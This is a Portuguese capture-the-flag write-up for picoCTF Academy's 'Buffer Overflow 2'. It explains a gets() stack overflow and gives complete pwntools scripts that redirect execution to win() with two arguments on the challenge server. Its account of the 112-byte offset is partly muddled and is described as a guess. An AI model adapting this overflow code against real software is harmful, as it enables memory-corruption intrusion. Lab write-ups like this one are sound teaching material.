# Write-up — picoCTF Academy: Buffer Overflow 2

*Binary exploitation (pwn) — ret2win com argumentos*

## O desafio

**Buffer Overflow 2** é o terceiro da série clássica de pwn do picoCTF (depois do 0 e do 1), resolvido aqui numa instância do picoCTF Academy hospedada em `xebec.cylabacademy.net`. A diferença para o Buffer Overflow 1 é que a função `win()` não basta ser chamada: ela também confere dois argumentos inteiros específicos antes de liberar a flag.

## TL;DR

A função `vuln()` lê a entrada com `gets()` num buffer sem checagem de tamanho. Isso permite sobrescrever o endereço de retorno na pilha, redirecionando a execução para `win()` — e, como `win()` espera dois argumentos, é preciso empilhar também esses valores logo depois do endereço de retorno falso.

## Análise do binário

Abrindo o `vuln` no Ghidra, a função chamada por `main()` para ler os dados é:

```c
void vuln(void)
{
  char local_70 [104];
  
  gets(local_70);
  puts(local_70);
  return;
}
```

Dois pontos chamam atenção:

- `gets()` não recebe limite de tamanho — qualquer entrada maior que 104 bytes estoura o buffer e começa a sobrescrever o resto do quadro de pilha (EBP salvo, endereço de retorno, e daí em diante).
- O nome `local_70` não é arbitrário: no Ghidra, `local_XX` indica o deslocamento em **hexadecimal** da variável em relação ao EBP. `0x70` em decimal é **112** — ou seja, a distância real entre o início do buffer e o EBP salvo é 112 bytes, não necessariamente "tamanho do array + 4" que normalmente se assume.

## Localizando os endereços

Com o binário aberto no GDB:

```
info address win
info address main
```

Isso deu os dois endereços usados no payload: `0x080491e6` para `win` e `0x080492f5` para `main` (usado como "endereço de retorno" depois de `win()` terminar, só para o programa não travar de forma feia).

## Primeira tentativa

```python
from pwn import *

p = remote("xebec.cylabacademy.net", 21744)
payload = b'A' * 108  # 104 (buffer) + 4 (EBP salvo) — supondo
payload += p32(0x080491e6)  # endereço de win
payload += p32(0x80492f5)   # endereço de retorno
payload += p32(-0x35010ff3, sign='signed')  # argumento 1
payload += p32(-0xff20ff3, sign='signed')   # argumento 2
p.sendline(payload)
print(p.recvall().decode('utf-8', errors='replace'))
```

Essa primeira tentativa partiu de uma conta razoável — tamanho do buffer (104) mais os 4 bytes do EBP salvo = 108 — mas deu erro.&#32;

## Ajustando o offset

Depois de bastante tentativa e erro, a saída foi olhar de novo para o nome da variável: `local_70` já é o deslocamento até o EBP, em hexadecimal. Convertendo `0x70` para decimal dá **112** — e foi esse o número, usado como um chute meu, que fechou o exploit:

```python
from pwn import *

p = remote("xebec.cylabacademy.net", 21744)
payload = b'A' * 112
payload += p32(0x080491e6)  # endereço de win (via "info address win" no GDB)
payload += p32(0x80492f5)   # endereço de retorno (endereço de main, via "info address main")
payload += p32(-0x35010ff3, sign='signed')  # argumento 1
payload += p32(-0xff20ff3, sign='signed')   # argumento 2
p.sendline(payload)
print(p.recvall().decode('utf-8', errors='replace'))
```

## Resultado

Com o offset de 112 bytes, o payload sobrescreve exatamente o endereço de retorno de `vuln()` com o endereço de `win()`, empilha um endereço de retorno "de mentira" (`main`) e, logo em seguida, os dois argumentos esperados. `win()` então abre o `flag.txt` do servidor remoto e imprime seu conteúdo — que veio no formato `academy{...}`, como nos outros desafios dessa série no picoCTF Academy.
